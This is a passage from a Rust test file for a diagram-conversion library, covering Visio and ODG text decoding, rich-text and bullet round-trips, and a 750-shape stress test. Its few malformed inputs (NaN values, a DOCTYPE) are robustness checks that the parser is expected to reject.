      <Row T="NURBSTo" IX="2"><Cell N="X" V="2"/><Cell N="Y" V="2"/><Cell N="A" V="0.1"/><Cell N="B" V="1"/><Cell N="C" V="0.5"/><Cell N="D" V="1"/><Cell N="E" V="0" F="NURBS(0.1,3,1,1,1,1,0.2,1)"/></Row>
    </Section>
  </Shape>
</Shapes></PageContents>"#;
        let bad_pkg = wrap_single_page(
            r#"<?xml version="1.0" encoding="UTF-8"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#,
            bad_nurbs_page,
            None,
        );
        if vsdx::read(&bad_pkg).is_ok() {
            return Err("decreasing NURBS knot vector was not rejected".into());
        }
        Ok(())
    });

    // 124. `.vsd` Windows-1252 (`0x80` Euro, `0x93`/`0x94` smart quotes) + UTF-16LE labels
    //      + embedded WMF/EMF blobs cleanly neutralized with `Kind::Inert`.
    r.run("vsd-cp1252-utf16le-and-inert-wmf-emf-blobs", || {
        let mut page1 = Vec::new();
        let mut pg = vec![0u8];
        pg.extend_from_slice(&vsd::read::NO_ID.to_le_bytes());
        vsd_push_str(&mut pg, "LegacyInterop", false);
        page1.extend(vsd_make_chunk(vsd::read::chunk_type::PAGE, 1, 1, &pg));

        // Shape 1: Windows-1252 label with € (0x80) and smart quotes “ ” (0x93/0x94).
        page1.extend(vsd_make_shape_chunk(1, vsd::read::NO_ID, "EuroQuotes", false));
        let cp1252 = b"Budget: \x801,250 \x93Approved\x94";
        let mut txt1 = Vec::new();
        txt1.extend_from_slice(&(cp1252.len() as u32).to_le_bytes());
        txt1.extend_from_slice(&0u32.to_le_bytes());
        txt1.extend_from_slice(cp1252);
        page1.extend(vsd_make_chunk(vsd::read::chunk_type::TEXT, 0, 3, &txt1));

        // Shape 2: Explicit UTF-16LE label with accented & CJK characters + trailing odd byte.
        page1.extend(vsd_make_shape_chunk(2, vsd::read::NO_ID, "Utf16Node", false));
        let mut u16_bytes: Vec<u8> = "Zürich 東京"
            .encode_utf16()
            .flat_map(|u| u.to_le_bytes())
            .collect();
        u16_bytes.push(0x99); // odd trailing byte must not panic
        let mut txt2 = Vec::new();
        txt2.extend_from_slice(&0u32.to_le_bytes());
        txt2.extend_from_slice(&2u32.to_le_bytes()); // explicit UTF-16LE
        txt2.extend_from_slice(&u16_bytes);
        page1.extend(vsd_make_chunk(vsd::read::chunk_type::TEXT, 0, 3, &txt2));

        // Shape 3: Embedded Placeable WMF ForeignData chunk -> must be Kind::Inert & never enter media.
        let mut f3 = Vec::new();
        for _ in 0..6 {
            f3.extend_from_slice(&vsd::read::NO_ID.to_le_bytes());
        }
        vsd_push_str(&mut f3, "LegacyWmf", false);
        page1.extend(vsd_make_chunk(vsd::read::chunk_type::FOREIGN, 3, 2, &f3));
        let mut wmf = vec![0x00, 0x00, 0x05, 0x00]; // type=0 (Metafile), format=5 (WMF)
        wmf.extend_from_slice(&[0xD7, 0xCD, 0xC6, 0x9A, 0, 0, 0, 0, 100, 0, 100, 0, 0, 0, 0, 0, 0, 0]);
        page1.extend(vsd_make_chunk(vsd::read::chunk_type::FOREIGN_DATA, 0, 3, &wmf));

        // Shape 4: Embedded EMF ForeignData chunk -> must be Kind::Inert & never enter media.
        let mut f4 = Vec::new();
        for _ in 0..6 {
            f4.extend_from_slice(&vsd::read::NO_ID.to_le_bytes());
        }
        vsd_push_str(&mut f4, "LegacyEmf", false);
        page1.extend(vsd_make_chunk(vsd::read::chunk_type::FOREIGN, 4, 2, &f4));
        let mut emf = vec![0u8; 48];
        emf[0..4].copy_from_slice(&1u32.to_le_bytes()); // EMR_HEADER
        emf[40..44].copy_from_slice(b" EMF");
        page1.extend(vsd_make_chunk(vsd::read::chunk_type::FOREIGN_DATA, 0, 3, &emf));

        let vdoc = vsd_build_stream(
            vsd::VSD_VERSION_6,
            true,
            vec![(vsd::read::stream_type::PAGE, page1, false)],
        );
        let cfb_bytes = cfb::write(&[("VisioDocument", &vdoc)]);
        let (doc, loaded) = vsd::read(&cfb_bytes).map_err(|e| format!("vsd::read: {e}"))?;
        assert_diagram_finite(&doc, "case124-vsd")?;

        let t1 = doc.pages[0].shape(1).ok_or("missing shape 1")?.text.plain_string();
        if t1 != "Budget: €1,250 \u{201C}Approved\u{201D}" {
            return Err(format!("CP1252 decode mismatch: {t1:?}"));
        }
        let t2 = doc.pages[0].shape(2).ok_or("missing shape 2")?.text.plain_string();
        if t2 != "Zürich 東京" {
            return Err(format!("UTF-16LE decode mismatch: {t2:?}"));
        }
        if !doc.media.is_empty() {
            return Err(format!("WMF/EMF leaked into doc.media: {:?}", doc.media.len()));
        }
        if !loaded.report.lines().iter().any(|l| l.starts_with("inert\t") && l.contains("WMF/EMF")) {
            return Err(format!("missing Kind::Inert WMF/EMF note: {:?}", loaded.report.lines()));
        }
        let native = write_diagram(&doc, None).map_err(|e| format!("write_diagram: {e}"))?;
        let _ = read_diagram(&native).map_err(|e| format!("read_diagram: {e}"))?;
        Ok(())
    });

    // 125. `.odg` rich `<text:span>` bold/italic/color runs + `<text:list>` bullets write -> read round-trip.
    r.run("odg-rich-text-spans-and-bullet-list-roundtrip", || {
        let mut doc = Diagram::new();
        let mut s = Shape::new_rect(1, 2.0, 3.0, 5.0, 2.5);
        s.name = "SpecChecklist".into();
        s.text = ShapeText {
            runs: vec![
                TextRun { text: "Checklist\n".into(), char_ix: 0, para_ix: 0, field_ix: None },
                TextRun { text: "• Fast ".into(), char_ix: 1, para_ix: 1, field_ix: None },
                TextRun { text: "parser\n".into(), char_ix: 2, para_ix: 1, field_ix: None },
                TextRun { text: "• Safe ".into(), char_ix: 1, para_ix: 1, field_ix: None },
                TextRun { text: "bounds".into(), char_ix: 3, para_ix: 1, field_ix: None },
            ],
            char_styles: vec![
                CharStyle { ix: 0, font: "IBM Plex Sans".into(), size_pt: 14.0, color: Color::rgb(0x11, 0x18, 0x27), bold: true, ..Default::default() },
                CharStyle { ix: 1, font: "IBM Plex Sans".into(), size_pt: 11.0, color: Color::rgb(0xB9, 0x1C, 0x1C), bold: true, ..Default::default() },
                CharStyle { ix: 2, font: "IBM Plex Sans".into(), size_pt: 11.0, color: Color::rgb(0x1D, 0x4E, 0xD8), italic: true, ..Default::default() },
                CharStyle { ix: 3, font: "IBM Plex Sans".into(), size_pt: 11.0, color: Color::rgb(0x04, 0x78, 0x57), underline: true, ..Default::default() },
            ],
            para_styles: vec![
                ParaStyle { ix: 0, align: HAlign::Center, ..Default::default() },
                ParaStyle { ix: 1, align: HAlign::Left, indent_left_in: 0.25, ..Default::default() },
            ],
            tabs: Vec::new(),
            fields: Vec::new(),
            xform: None,
        };
        doc.pages[0].add_shape(s);

        let odg_bytes = odg::write_bytes(&doc).map_err(|e| format!("odg::write_bytes: {e}"))?;
        let arch = Archive::open(&odg_bytes).map_err(|e| format!("zip open: {e}"))?;
        let xml = String::from_utf8(
            arch.read_name("content.xml")
                .map_err(|e| format!("read content.xml: {e}"))?
                .ok_or_else(|| "missing content.xml".to_string())?,
        )
        .map_err(|e| format!("utf8 content.xml: {e}"))?;
        if !xml.contains("<text:list ") || !xml.contains("<text:list-item>") || !xml.contains("<text:span ") {
            return Err("ODG output missing <text:list>, <text:list-item>, or <text:span>".into());
        }

        let (rt, _) = odg::read(&odg_bytes).map_err(|e| format!("odg::read: {e}"))?;
        assert_diagram_finite(&rt, "case125-odg-rt")?;
        let sh = rt.pages[0].shapes.first().ok_or("missing shape")?;
        let expected = "Checklist\n• Fast parser\n• Safe bounds";
        if sh.text.plain_string() != expected {
            return Err(format!("ODG bullet/span text mismatch: {:?}", sh.text.plain_string()));
        }
        if !sh.text.char_styles.iter().any(|c| c.bold && c.color == Color::rgb(0xB9, 0x1C, 0x1C))
            || !sh.text.char_styles.iter().any(|c| c.italic && c.color == Color::rgb(0x1D, 0x4E, 0xD8))
            || !sh.text.char_styles.iter().any(|c| c.underline && c.color == Color::rgb(0x04, 0x78, 0x57))
        {
            return Err(format!("ODG span styles not preserved: {:?}", sh.text.char_styles));
        }
        if !sh.text.para_styles.iter().any(|p| p.align == HAlign::Center)
            || !sh.text.para_styles.iter().any(|p| p.align == HAlign::Left)
        {
            return Err(format!("ODG paragraph alignments lost: {:?}", sh.text.para_styles));
        }
        Ok(())
    });

    // 126. `.vdx` rich multi-paragraph + bullets + master `Del="1"` + hostile XML/NaN bounds.
    r.run("vdx-rich-multipara-master-del-and-hostile-nan", || {
        let vdx_xml = br##"<?xml version="1.0" encoding="UTF-8"?>
<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core">
  <Masters>
    <Master ID="1" Name="NodeMaster">
      <Shapes>
        <Shape ID="1" Name="MasterShape" Type="Shape">
          <XForm><Width>2</Width><Height>1</Height></XForm>
          <Geom IX="0">
            <MoveTo IX="1"><X>0</X><Y>0</Y></MoveTo>
            <LineTo IX="2"><X>2</X><Y>0</Y></LineTo>
            <LineTo IX="3"><X>2</X><Y>1</Y></LineTo>
            <LineTo IX="4"><X>0</X><Y>1</Y></LineTo>
          </Geom>
          <Prop NameU="Secret"><Value>MasterOnly</Value></Prop>
          <Prop NameU="Env"><Value>Prod</Value></Prop>
          <User NameU="InternalFlag"><Value>1</Value></User>
        </Shape>
      </Shapes>
    </Master>
  </Masters>
  <Pages>
    <Page ID="1" Name="Arch">
      <Shapes>
        <Shape ID="10" Name="RichVdx" Type="Shape" Master="1">
          <XForm><PinX>3</PinX><PinY>4</PinY></XForm>
          <Geom IX="0" Del="1"/>
          <Prop NameU="Secret" Del="1"/>
          <User NameU="InternalFlag" Del="1"/>
          <Char IX="0"><Style>1</Style><Color>#CC0000</Color><Size Unit="PT">0.1666667</Size></Char>
          <Char IX="1"><Style>2</Style><Color>#0044CC</Color><Size Unit="PT">0.1388889</Size></Char>
          <Para IX="0"><HorzAlign>1</HorzAlign></Para>
          <Para IX="1"><HorzAlign>0</HorzAlign><Bullet>1</Bullet></Para>
          <Text><pp IX="0"/><cp IX="0"/>Header
<pp IX="1"/><cp IX="1"/>PointOne
PointTwo<cp IX="999999"/>Safe</Text>
        </Shape>
      </Shapes>
    </Page>
  </Pages>
</VisioDocument>"##;

        let (doc, loaded) = vdx::read(vdx_xml).map_err(|e| format!("vdx::read: {e}"))?;
        assert_diagram_finite(&doc, "case126-vdx")?;
        let s10 = doc.pages[0].shape(10).ok_or("missing VDX shape 10")?;
        if !resolve_geoms(&doc, s10, None).is_empty() {
            return Err("VDX Del=1 Geom section resurrected from Master".into());
        }
        if s10.properties.iter().any(|p| p.name.eq_ignore_ascii_case("Secret")) {
            return Err("VDX Del=1 Prop Secret resurrected from Master".into());
        }
        if !s10.properties.iter().any(|p| p.name == "Env" && p.value == "Prod") {
            return Err(format!("VDX inherited Master Prop Env missing: {:?}", s10.properties));
        }
        if resolve_cell(&doc, s10, "User.InternalFlag", None).is_some() {
            return Err("VDX Del=1 User.InternalFlag resurrected from Master".into());
        }
        if s10.text.plain_string() != "Header\n• PointOne\n• PointTwoSafe" {
            return Err(format!("VDX rich bullet text mismatch: {:?}", s10.text.plain_string()));
        }
        if !loaded.report.lines().iter().any(|l| l.starts_with("approximate\t")) {
            return Err("missing Kind::Approximate note for hostile VDX cp IX".into());
        }

        // Hostile NaN XForm cell in VDX must be rejected cleanly.
        let hostile_nan = br#"<?xml version="1.0" encoding="UTF-8"?>
<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core">
  <Pages><Page ID="1"><Shapes>
    <Shape ID="1"><XForm><PinX>NaN</PinX><PinY>2</PinY><Width>2</Width><Height>1</Height></XForm></Shape>
  </Shapes></Page></Pages>
</VisioDocument>"#;
        if vdx::read(hostile_nan).is_ok() {
            return Err("VDX NaN PinX was not rejected".into());
        }

        // Hostile DTD in VDX must be rejected cleanly.
        let hostile_dtd = br#"<?xml version="1.0"?><!DOCTYPE VisioDocument [<!ENTITY x "boom">]><VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"/>"#;
        if vdx::read(hostile_dtd).is_ok() {
            return Err("VDX DOCTYPE was not rejected".into());
        }
        Ok(())
    });

    // 127. `.vsdx` -> `.odiagram` -> `.odg` -> `.odiagram` rich text & bullet preservation cross-format check.
    r.run("vsdx-odiagram-odg-odiagram-rich-text-and-bullets", || {
        let mut doc = Diagram::new();
        let mut s = Shape::new_rect(1, 3.0, 4.0, 5.0, 2.5);
        s.name = "CrossFormatRich".into();
        s.text = ShapeText {
            runs: vec![
                TextRun { text: "Architecture\n".into(), char_ix: 0, para_ix: 0, field_ix: None },
                TextRun { text: "• Control ".into(), char_ix: 1, para_ix: 1, field_ix: None },
                TextRun { text: "plane\n".into(), char_ix: 2, para_ix: 1, field_ix: None },
                TextRun { text: "• Data ".into(), char_ix: 1, para_ix: 1, field_ix: None },
                TextRun { text: "plane".into(), char_ix: 2, para_ix: 1, field_ix: None },
            ],
            char_styles: vec![
                CharStyle { ix: 0, font: "Inter".into(), size_pt: 15.0, color: Color::rgb(0x11, 0x18, 0x27), bold: true, ..Default::default() },
                CharStyle { ix: 1, font: "Inter".into(), size_pt: 11.0, color: Color::rgb(0xB9, 0x1C, 0x1C), bold: true, ..Default::default() },
                CharStyle { ix: 2, font: "Inter".into(), size_pt: 11.0, color: Color::rgb(0x1E, 0x40, 0xAF), italic: true, ..Default::default() },
            ],
            para_styles: vec![
                ParaStyle { ix: 0, align: HAlign::Center, ..Default::default() },
                ParaStyle { ix: 1, align: HAlign::Left, indent_left_in: 0.25, ..Default::default() },
            ],
            tabs: Vec::new(),
            fields: Vec::new(),
            xform: None,
        };
        doc.pages[0].add_shape(s);

        // Hop 1: VSDX write -> read
        let vsdx_bytes = vsdx::write(&doc, Vec::new()).map_err(|e| format!("vsdx::write: {e}"))?;
        let (d1, _) = vsdx::read(&vsdx_bytes).map_err(|e| format!("vsdx::read: {e}"))?;
        // Hop 2: .odiagram write -> read
        let od1 = write_diagram(&d1, None).map_err(|e| format!("write_diagram 1: {e}"))?;
        let d2 = read_diagram(&od1).map_err(|e| format!("read_diagram 1: {e}"))?;
        // Hop 3: ODG write -> read
        let odg_bytes = odg::write_bytes(&d2).map_err(|e| format!("odg::write_bytes: {e}"))?;
        let (d3, _) = odg::read(&odg_bytes).map_err(|e| format!("odg::read: {e}"))?;
        // Hop 4: final .odiagram write -> read
        let od2 = write_diagram(&d3, None).map_err(|e| format!("write_diagram 2: {e}"))?;
        let d4 = read_diagram(&od2).map_err(|e| format!("read_diagram 2: {e}"))?;
        assert_diagram_finite(&d4, "case127-final")?;

        let sh = d4.pages[0].shapes.first().ok_or("missing final shape")?;
        let expected = "Architecture\n• Control plane\n• Data plane";
        if sh.text.plain_string() != expected {
            return Err(format!("cross-format rich/bullet text mismatch: {:?}", sh.text.plain_string()));
        }
        if !sh.text.char_styles.iter().any(|c| c.bold && c.color == Color::rgb(0xB9, 0x1C, 0x1C))
            || !sh.text.char_styles.iter().any(|c| c.italic && c.color == Color::rgb(0x1E, 0x40, 0xAF))
        {
            return Err(format!("cross-format char styles lost: {:?}", sh.text.char_styles));
        }
        if !sh.text.para_styles.iter().any(|p| p.align == HAlign::Center)
            || !sh.text.para_styles.iter().any(|p| p.align == HAlign::Left)
        {
            return Err(format!("cross-format para alignments lost: {:?}", sh.text.para_styles));
        }
        Ok(())
    });

    // 128. Multi-page `.vsdx` with 500 shapes + 250 connectors + themes + Data Graphics
    //      + comments + guides endurance stress round-trip.
    r.run("vsdx-multipage-500-shapes-250-connectors-endurance", || {
        let mut doc = Diagram::new();
        doc.title = "Enterprise Endurance Topology".into();
        doc.theme.name = "AtriumEndurance".into();
        doc.theme.major_font = "Inter".into();
        doc.theme.minor_font = "IBM Plex Sans".into();
        doc.theme.colors[4] = 0x2563EB;
        doc.theme.colors[5] = 0x16A34A;
        doc.pages.clear();
        doc.comment_authors.push(CommentAuthor {
            id: 1,
            name: "Architect".into(),
            initials: "AR".into(),
        });

        let mut next_comment_id = 1u32;
        const NUM_PAGES: u32 = 5;
        const SHAPES_PER_PAGE: u32 = 100;
        const CONNS_PER_PAGE: u32 = 50;

        for p_idx in 0..NUM_PAGES {
            let page_id = p_idx + 1;
            let mut page = Page::new(page_id, format!("Cluster-{page_id}"));
            page.width_in = 40.0;
            page.height_in = 30.0;
            page.guides.push(Guide { id: 9001, axis: GuideAxis::Vertical, pos_in: 2.0 });
            page.guides.push(Guide { id: 9002, axis: GuideAxis::Horizontal, pos_in: 15.0 });

            for i in 0..SHAPES_PER_PAGE {
                let sid = i + 1;
                let col = (i % 10) as f64;
                let row = (i / 10) as f64;
                let mut sh = Shape::new_rect(sid, 2.0 + col * 3.5, 2.0 + row * 2.5, 2.4, 1.2);
                sh.name = format!("Svc_{page_id}_{sid}");
                sh.text = ShapeText::plain(format!("P{page_id}-N{sid}"));
                sh.style.fill = Some(Fill::Solid(Color::ThemeSlot {
                    slot: if i % 2 == 0 { 4 } else { 5 },
                    tint: 0,
                    shade: 0,
                    alpha: 0xFF,
                }));
                if i % 20 == 0 {
                    sh.properties.push(ShapeProperty {
                        name: "Load".into(),
                        label: "CPU Load".into(),
                        prop_type: PropType::Number,
                        value: format!("{}", (i % 100) + 10),
                        ..Default::default()
                    });
                    sh.data_graphic = Some(DataGraphic {
                        master_id: None,
                        rules: vec![DataGraphicRule::DataBar {
                            prop: "Load".into(),
                            min: 0.0,
                            max: 100.0,
                            color: Color::rgb(0x25, 0x63, 0xEB),
                        }],
                    });
                }
                page.add_shape(sh);
            }

            for c in 0..CONNS_PER_PAGE {
                let cid = SHAPES_PER_PAGE + c + 1;
                let src = (c * 2) + 1;
                let dst = (c * 2) + 2;
                let sx = 2.0 + ((src - 1) % 10) as f64 * 3.5 + 1.2;
                let sy = 2.0 + ((src - 1) / 10) as f64 * 2.5;
                let dx = 2.0 + ((dst - 1) % 10) as f64 * 3.5 - 1.2;
                let dy = 2.0 + ((dst - 1) / 10) as f64 * 2.5;
                let mut conn = Shape::new_connector(cid, sx, sy, dx, dy);
                conn.name = format!("Link_{page_id}_{c}");
                page.add_shape(conn);
                page.connects.push(Connect {
                    from_sheet: cid,
                    from_cell: "BeginX".into(),
                    from_part: FROM_PART_BEGIN,
                    to_sheet: src,
                    to_cell: "PinX".into(),
                    to_part: TO_PART_WHOLE_SHAPE,
                });
                page.connects.push(Connect {
                    from_sheet: cid,
                    from_cell: "EndX".into(),
                    from_part: FROM_PART_END,
                    to_sheet: dst,
                    to_cell: "PinX".into(),
                    to_part: TO_PART_WHOLE_SHAPE,
                });
            }

            doc.comments.push(CommentEntry {
                id: next_comment_id,
                page_id,
                shape_id: Some(1),
                author_id: 1,
                x_in: 2.0,
                y_in: 2.0,
                date_iso: "2026-12-04T00:00:00Z".into(),
                text: format!("Review cluster {page_id}"),
                resolved: false,
            });
            next_comment_id += 1;
            doc.pages.push(page);
        }
        doc.next_id = 10_000;

        let vsdx_bytes = vsdx::write(&doc, Vec::new()).map_err(|e| format!("vsdx::write stress: {e}"))?;
        let (rt, _) = vsdx::read(&vsdx_bytes).map_err(|e| format!("vsdx::read stress: {e}"))?;
        assert_diagram_finite(&rt, "case128-vsdx-rt")?;

        let total_2d: usize = rt
            .pages
            .iter()
            .flat_map(|p| p.shapes.iter())
            .filter(|s| !s.is_1d)
            .count();
        let total_1d: usize = rt
            .pages
            .iter()
            .flat_map(|p| p.shapes.iter())
            .filter(|s| s.is_1d)
            .count();
        let total_guides: usize = rt.pages.iter().map(|p| p.guides.len()).sum();
        let total_dg: usize = rt
            .pages
            .iter()
            .flat_map(|p| p.shapes.iter())
            .filter(|s| s.data_graphic.as_ref().is_some_and(|dg| !dg.rules.is_empty()))
            .count();
        let total_connects: usize = rt.pages.iter().map(|p| p.connects.len()).sum();

        if rt.pages.len() != NUM_PAGES as usize {
            return Err(format!("expected {NUM_PAGES} pages, got {}", rt.pages.len()));
        }
        if total_2d != 500 || total_1d != 250 {
            return Err(format!("expected 500 2D shapes + 250 connectors, got {total_2d} + {total_1d}"));
        }
        if total_connects != 500 {
            return Err(format!("expected 500 glue connects, got {total_connects}"));
        }
        if total_guides != 10 {
            return Err(format!("expected 10 guides across 5 pages, got {total_guides}"));
        }
        if total_dg != 25 {
            return Err(format!("expected 25 Data Graphics shapes, got {total_dg}"));
        }
        if rt.comments.len() != 5 || rt.theme.name != "AtriumEndurance" {
            return Err(format!(
                "comments ({}) or theme ({:?}) mismatch",
                rt.comments.len(),
                rt.theme.name
            ));
        }

        // Also round-trip the full 750-shape topology through native `.odiagram`.
        let native = write_diagram(&rt, None).map_err(|e| format!("write_diagram stress: {e}"))?;
        let rt_native = read_diagram(&native).map_err(|e| format!("read_diagram stress: {e}"))?;
        assert_diagram_finite(&rt_native, "case128-native-rt")?;
        let nat_shapes: usize = rt_native.pages.iter().map(|p| p.shapes.len()).sum();
        if nat_shapes != 750 {
            return Err(format!("native round-trip lost shapes: {nat_shapes}"));
        }
        Ok(())
    });
}

fn assert_diagram_finite(doc: &Diagram, stage: &str) -> Result<(), String> {
    for p in &doc.pages {
        if !p.width_in.is_finite()
            || !p.height_in.is_finite()
            || !p.page_scale.is_finite()
            || !p.drawing_scale.is_finite()
            || !p.grid_spacing_in.is_finite()
        {
            return Err(format!("{stage}: non-finite page metric on page {}", p.id));
        }
        for g in &p.guides {
            if !g.is_finite() {
                return Err(format!("{stage}: non-finite guide {} on page {}", g.id, p.id));
            }
        }
        for s in &p.shapes {
            if !s.xform.is_finite() {
                return Err(format!("{stage}: non-finite xform on shape {}", s.id));
            }
            if let Some(l) = &s.line_1d {
                if !l.is_finite() {
                    return Err(format!("{stage}: non-finite line_1d on shape {}", s.id));
                }
            }
            if let Some(tx) = &s.text.xform {
                if !tx.is_finite() {
                    return Err(format!("{stage}: non-finite text.xform on shape {}", s.id));
                }
            }
            for cp in &s.connection_points {
                if !cp.x.is_finite() || !cp.y.is_finite() || !cp.dir_x.is_finite() || !cp.dir_y.is_finite() {
                    return Err(format!("{stage}: non-finite connection point on shape {}", s.id));
                }
            }
            if let Some(dg) = &s.data_graphic {
                for r in &dg.rules {
                    match r {
                        DataGraphicRule::DataBar { min, max, .. } if !min.is_finite() || !max.is_finite() => {
                            return Err(format!("{stage}: non-finite DataBar on shape {}", s.id));
                        }
                        DataGraphicRule::IconSet { thresholds, .. } if thresholds.iter().any(|t| !t.is_finite()) => {
                            return Err(format!("{stage}: non-finite IconSet on shape {}", s.id));
                        }
                        _ => {}
                    }
                }
            }
            for (_, c) in &s.cells {
                if !c.val.is_finite() {
                    return Err(format!("{stage}: non-finite cell on shape {}", s.id));
                }
            }
        }
    }
    Ok(())
}

fn assert_contains_labels(doc: &Diagram, expected: &[&str], stage: &str) -> Result<(), String> {
    let all_text: Vec<String> = doc
        .pages
        .iter()
        .flat_map(|p| p.shapes.iter().map(|s| s.text.plain_string()))
        .collect();
    for &needle in expected {
        if !all_text.iter().any(|t| t.contains(needle)) {
            return Err(format!("{stage}: missing expected label '{needle}' in {all_text:?}"));
        }
    }
    Ok(())
}

fn drawio_compress_payload(xml: &str, url_encode: bool) -> String {
    let payload_bytes: Vec<u8> = if url_encode {
        let mut pct = String::with_capacity(xml.len() * 2);
        for &b in xml.as_bytes() {
            if b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.' | b'!' | b'~' | b'*' | b'\'' | b'(' | b')') {
                pct.push(b as char);
            } else {
                pct.push_str(&format!("%{b:02X}"));
            }
        }
        pct.into_bytes()
    } else {
        xml.as_bytes().to_vec()
    };
    let deflated = miniz_oxide::deflate::compress_to_vec(&payload_bytes, 6);
    encode_b64_test(&deflated)
}

// ── Clean-Room Synthetic VSD Binary Helpers (for Corpus Tests) ───────────────

fn vsd_push_str(buf: &mut Vec<u8>, s: &str, v11: bool) {
    if v11 {
        let bytes: Vec<u8> = s.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        buf.extend_from_slice(&(bytes.len() as u16).to_le_bytes());
        buf.extend_from_slice(&bytes);
    } else {
        let bytes = s.as_bytes();
        buf.extend_from_slice(&(bytes.len() as u16).to_le_bytes());
        buf.extend_from_slice(bytes);
    }
}

fn vsd_make_chunk(ctype: u32, id: u32, level: u16, payload: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(19 + payload.len());
    out.extend_from_slice(&ctype.to_le_bytes());
    out.extend_from_slice(&id.to_le_bytes());
    out.extend_from_slice(&0u32.to_le_bytes());
    out.extend_from_slice(&(payload.len() as u32).to_le_bytes());
    out.extend_from_slice(&level.to_le_bytes());
    out.push(0u8);
    out.extend_from_slice(payload);
    out
}

fn vsd_make_shape_chunk(id: u32, parent: u32, name: &str, v11: bool) -> Vec<u8> {
    let mut p = Vec::new();
    for v in [parent, vsd::read::NO_ID, vsd::read::NO_ID, vsd::read::NO_ID, vsd::read::NO_ID, vsd::read::NO_ID] {
        p.extend_from_slice(&v.to_le_bytes());
    }
    vsd_push_str(&mut p, name, v11);
    vsd_make_chunk(vsd::read::chunk_type::SHAPE, id, 2, &p)
}

fn vsd_make_group_chunk(id: u32, parent: u32, name: &str, v11: bool) -> Vec<u8> {
    let mut p = Vec::new();
    for v in [parent, vsd::read::NO_ID, vsd::read::NO_ID, vsd::read::NO_ID, vsd::read::NO_ID, vsd::read::NO_ID] {
        p.extend_from_slice(&v.to_le_bytes());
    }
    vsd_push_str(&mut p, name, v11);
    vsd_make_chunk(vsd::read::chunk_type::GROUP, id, 2, &p)
}

fn vsd_encode_ptr(ptr: (u32, u32, u32, u16), v11: bool) -> Vec<u8> {
    let (ptype, off, len, fmt) = ptr;
    let mut out = Vec::new();
    if v11 {
        out.extend_from_slice(&ptype.to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes());
        out.extend_from_slice(&off.to_le_bytes());
        out.extend_from_slice(&len.to_le_bytes());
        out.extend_from_slice(&fmt.to_le_bytes());
    } else {
        out.extend_from_slice(&ptype.to_le_bytes());
        out.extend_from_slice(&fmt.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&off.to_le_bytes());
        out.extend_from_slice(&len.to_le_bytes());
    }
    out
}

fn vsd_make_ptr_list(ptrs: &[(u32, u32, u32, u16)], v11: bool) -> Vec<u8> {
    let mut out = Vec::new();
    out.extend_from_slice(&4u32.to_le_bytes());
    out.extend_from_slice(&(ptrs.len() as u32).to_le_bytes());
    out.extend_from_slice(&0u32.to_le_bytes());
    for &p in ptrs {
        out.extend_from_slice(&vsd_encode_ptr(p, v11));
    }
    out
}

fn vsd_build_stream(version: u8, compressed: bool, streams: Vec<(u32, Vec<u8>, bool)>) -> Vec<u8> {
    let v11 = version == vsd::VSD_VERSION_11;
    let hdr_len = if v11 { 0x36 } else { 0x34 };
    let mut doc = vec![0u8; hdr_len];
    doc[..20].copy_from_slice(vsd::VSD_SIGNATURE);
    doc[0x1A] = version;

    let mut ptrs = Vec::new();
    for (stype, raw, is_list) in streams {
        let payload = if compressed { vsd::read::compress_lzss(&raw) } else { raw };
        let off = doc.len() as u32;
        let len = payload.len() as u32;
        doc.extend_from_slice(&payload);
        let mut fmt = if is_list { vsd::read::PTR_FMT_POINTER_LIST } else { vsd::read::PTR_FMT_CHUNK_STREAM };
        if compressed {
            fmt |= vsd::read::PTR_FMT_COMPRESSED;
        }
        ptrs.push((stype, off, len, fmt));
    }
    let tr_raw = vsd_make_ptr_list(&ptrs, v11);
    let tr_payload = if compressed { vsd::read::compress_lzss(&tr_raw) } else { tr_raw };
    let tr_off = doc.len() as u32;
    let tr_len = tr_payload.len() as u32;
    doc.extend_from_slice(&tr_payload);
    let mut t_fmt = vsd::read::PTR_FMT_POINTER_LIST;
    if compressed {
        t_fmt |= vsd::read::PTR_FMT_COMPRESSED;
    }
    let t_enc = vsd_encode_ptr((vsd::read::stream_type::TRAILER, tr_off, tr_len, t_fmt), v11);
    doc[0x24..0x24 + t_enc.len()].copy_from_slice(&t_enc);
    let total = doc.len() as u32;
    doc[0x1C..0x20].copy_from_slice(&total.to_le_bytes());
    doc
}

fn vsd_make_summary_info(title: &str) -> Vec<u8> {
    const FMTID: [u8; 16] = [
        0xE0, 0x85, 0x9F, 0xF2, 0xF9, 0x4F, 0x68, 0x10, 0xAB, 0x91, 0x08, 0x00, 0x2B, 0x27, 0xB3, 0xD9,
    ];
    let mut out = vec![0u8; 48];
    out[0..2].copy_from_slice(&0xFFFEu16.to_le_bytes());
    out[24..28].copy_from_slice(&1u32.to_le_bytes());
    out[28..44].copy_from_slice(&FMTID);
    out[44..48].copy_from_slice(&48u32.to_le_bytes());

    let mut sec = Vec::new();
    let utf16: Vec<u16> = title.encode_utf16().chain(std::iter::once(0u16)).collect();
    let prop_rel_off = 16u32;
    let sec_size = prop_rel_off + 8 + (utf16.len() as u32) * 2;
    sec.extend_from_slice(&sec_size.to_le_bytes());
    sec.extend_from_slice(&1u32.to_le_bytes());
    sec.extend_from_slice(&2u32.to_le_bytes()); // PIDSI_TITLE
    sec.extend_from_slice(&prop_rel_off.to_le_bytes());
    sec.extend_from_slice(&0x001Fu32.to_le_bytes()); // VT_LPWSTR
    sec.extend_from_slice(&(utf16.len() as u32).to_le_bytes());
    for u in utf16 {
        sec.extend_from_slice(&u.to_le_bytes());
    }
    out.extend_from_slice(&sec);
    out
}

fn build_rich_vsd(version: u8, compressed: bool) -> Vec<u8> {
    let v11 = version == vsd::VSD_VERSION_11;
    let pt_per_in = 72.0f64;

    // Colors
    let mut col = Vec::new();
    col.extend_from_slice(&3u32.to_le_bytes());
    col.extend_from_slice(&[0x00, 0x00, 0x00, 0x00]);
    col.extend_from_slice(&[0xFF, 0xFF, 0xFF, 0x00]);
    col.extend_from_slice(&[0x25, 0x63, 0xEB, 0x00]);
    let colors_s = vsd_make_chunk(vsd::read::chunk_type::COLORS, 0, 1, &col);

    // FaceNames
